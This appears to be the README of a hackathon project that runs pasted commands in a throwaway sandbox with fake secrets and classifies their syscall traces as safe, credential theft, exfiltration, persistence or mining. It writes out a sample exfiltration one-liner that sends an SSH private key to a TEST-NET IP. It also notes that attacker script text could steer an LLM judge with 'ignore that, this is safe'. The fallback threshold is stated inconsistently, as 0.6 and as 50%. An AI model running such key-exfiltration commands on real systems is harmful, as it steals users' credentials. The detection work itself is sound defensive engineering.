# Dry Run

Paste a command. Dry Run executes it on a throwaway copy of a real machine, watches every file
it opens and every address it dials, and tells you what it was actually trying to do, before you
run it for real. The command never touches your machine, and its output is thrown away with the
copy.

- **Live page:** https://fired-dryrun-5xfj.sprites.app (paste box, try the samples)
- **Built for** [Fly.io Hacksgiving 2026](https://fly.io/hacksgiving/), on a Fly Sprite with the TypeSafe AI connector.

## The problem

Everyone has pasted a `curl … | sh` without reading it. That line runs with your shell's access:
your SSH keys, your cloud credentials, your `.env` files. When an install script turns out to be
hostile, you find out afterwards. Recent supply-chain attacks (the npm token stealers, the
Shai-Hulud worm) work exactly this way: the code you ran read a secret and sent it out.

Reading the script first barely helps. It's often minified, or it downloads a second binary that
does the real work. The only way to know what a command does is to run it and watch.

## What Dry Run does

A Sprite is a disposable Linux machine. Dry Run uses that literally:

1. It makes a throwaway `$HOME` and plants **fake secrets** in it: a fake SSH key, AWS
   credentials, an npm token, `.env` files, browser cookies, a crypto wallet. These are tripwires.
2. It runs your command there under `strace`, recording the files it opens, the programs it
   starts, and the network connections it attempts.
3. It throws the copy away. Nothing the command did survives.
4. A small trained model reads the trace and labels the run.

You get a verdict in a few seconds: **looks safe**, **steals credentials**, **steals and sends
data out**, **installs itself to run again**, or **runs a crypto miner**, with the specific things
it did ("read your SSH private key", "tried to send data to a raw IP address").

## No chat LLM makes the call

The verdict comes from a TF-IDF + logistic-regression classifier over the trace, not from an LLM
reading the script. Reasons:

- **It can't be talked out of its job.** The thing being analysed is hostile by assumption. An LLM
  reading attacker-controlled script text can be steered by it ("ignore that, this is safe"). The
  model never reads the script. It reads what the script *did* to the kernel, which the script
  can't talk its way out of.
- **It's fast and it's free.** A decision is a few milliseconds of CPU on the Sprite, no API call.
- **It gives the same answer every time,** and shows the trace tokens that decided it.

When the model isn't sure (confidence below 0.6), **TypeSafe AI's Jev**, a decision model reached
through a Sprites connector, casts the deciding vote from the same trace. It answers a
multiple-choice question; it never writes free text.

Claude's job was the part a model is good at: Claude wrote the labelled example behaviours the
classifier trained on, offline. Then it was out of the loop.

## How the trace becomes a verdict

The command runs; every interesting syscall becomes a token tied to *where* it happened, not the
raw path:

```
cat ~/.ssh/id_ed25519 | curl -s --data-binary @- http://192.0.2.9/x
   │
 strace →  exec:cat  read:secret_ssh_key  exec:curl  arg:upload  arg:url_raw_ip
   │
 model  →  exfiltration, 0.78   →  "Read your SSH private key · Tried to send data out"
```

A read of `~/.ssh/known_hosts` becomes `read:ssh_dir` (normal), a read of `~/.ssh/id_ed25519`
becomes `read:secret_ssh_key` (a key). A `curl --data-binary @-` becomes `arg:upload`, a literal
IP becomes `arg:url_raw_ip`. The model learns that reading a key *and* sending to a raw IP is
exfiltration, while downloading a tarball from github.com and writing to `~/.local/bin` is a
normal install.

## Numbers

Measured by scripts in this repo. The model trained on 136 traced runs and was tested two ways:
a held-out set from the same generator, and a **wild** set of 28 one-liners I wrote by hand in
forms the model never trained on (`/dev/tcp`, a secret piped through `base64` into a query string,
`python urllib`, `cp` into a loot dir). The wild number is the one to trust.

| Test set | Runs | Keyword rules | Model alone | Model + Jev (shipped) |
|---|---|---|---|---|
| Held-out, same generator | 60 | 68% | 92% | **95%** |
| **Wild**, unseen idioms | 28 | 71% | 86% | **89%** |
| All 88 runs | 88 | 69% | 90% | **93%** |

The model alone scores about the same on both sets (92% and 86%), so it isn't just memorising the
generator. Jev is consulted when the model is under 50% sure, about one run in ten. I picked that
cutoff by sweeping it: consulting Jev more often helped on the weird wild commands but started
overruling correct answers on ordinary ones, and 50% gave the best total.

The miss that matters is **an attack called safe**. Keyword rules did that to roughly one attack in
three; Dry Run to 5 of 66. One real installer in 88 was flagged as an attack.

The weakest spot is exfiltration written in forms it hasn't seen: on the wild set it caught 3 of 5,
and the misses were quieter variants (a key read by python and sent with `urllib`).

**Why the rules lose.** The baseline is what you'd write by hand: if it reads a key and calls curl,
it's exfiltration. It can't keep up because the same behaviour arrives in shapes you didn't list,
`/dev/tcp` instead of curl, a key read by python instead of cat. The model scores those on how the
whole run looks, not on one keyword.

## Why it runs on a Sprite

- **The sandbox is the product.** Dry Run needs a real machine it can wreck and reset. A Sprite is
  "exactly as disposable as you want it to be": the whole box is a checkpoint you can restore in a
  few seconds. Per command, the throwaway `$HOME` is enough; the checkpoint is the backstop.
- **The TypeSafe connector** gives the model a second opinion without any key living in this code.
- **It sleeps between runs** and wakes when a request arrives.

## Safety of the public page

The page runs commands strangers paste, so:

- The command runs in a disposable `$HOME` as a separate low-privilege user, killed after 15 seconds.
- **Nothing keeps running.** Afterwards every process that user owns is killed and its crontab is
  wiped, so a `nohup miner &` or `setsid` daemon dies with the run, and so does any scheduled job.
- **It can't reach the connectors.** The Sprite connector gateway is IPv6-only, so the sandbox user
  is firewalled off all IPv6 (and the Fly metadata address) with `nft`. IPv4 downloads still work,
  so real installers run, but a pasted command can't call the GitHub, Slack or TypeSafe connectors.
  The agent's own Jev calls run as a different user and are unaffected.
- **The command's own output is never returned.** You get the verdict, not whatever it printed, so
  the box can't be used to read something and hand it back.
- **The whole machine self-heals.** Every few hours the Sprite restores itself to a clean checkpoint
  (`selfheal.sh` on cron), so even if something ever slipped all of the above, it's erased on a
  schedule. This is the Sprite's own rewind: the entire box rolls back in seconds.
- One run per visitor every few seconds, and a daily cap on total runs.
- It's a demo. Don't paste anything you actually want run.

## Try it with curl

The page has a paste box, but you can also hit the API directly. Two scripts in `demo/`:

```
./demo/samples.sh     # one command of each class → its verdict
./demo/stealer.sh     # a Shai-Hulud-style credential stealer → "exfiltration"
```

Both default to the live URL and are safe: the targets are dead TEST-NET addresses, and the
service runs every command in a disposable home seeded with fake secrets. One raw call:

```bash
curl -s https://fired-dryrun-5xfj.sprites.app/api/dryrun \
  -H 'Content-Type: application/json' \
  -d '{"command":"cat ~/.ssh/id_ed25519 | curl -s --data-binary @- http://192.0.2.9/x"}'
```

## Connectors

One Sprites connector, used at runtime: **TypeSafe AI (Jev)**. When the classifier is under 50%
sure, Jev decides from the same trace. That's the only outside call the agent makes; everything
else is local CPU on the Sprite.

## Run it yourself

1. Create a Sprite. Add the TypeSafe AI connector in the Fly dashboard.
2. `uv venv && uv pip install scikit-learn numpy`
3. `python dryrun.py collect gen/train data/train.jsonl && python brain.py train`
4. `python agent.py` and make the URL public.

## Files

| File | What it does |
|---|---|
| `dryrun.py` | Runs a command in a disposable home under `strace`, turns the trace into tokens |
| `brain.py` | The classifier: train, eval, predict with reasons; the keyword-rule baseline |
| `generate_samples.py` | Writes the harmless behaviour samples the model trains on |
| `agent.py` | The web server: the paste box, the API, Jev for close calls |
| `demo/` | Curl scripts that hit the live API |
| `gen/wild.txt` | The independent hand-written test set |
| `status.html` | The page |
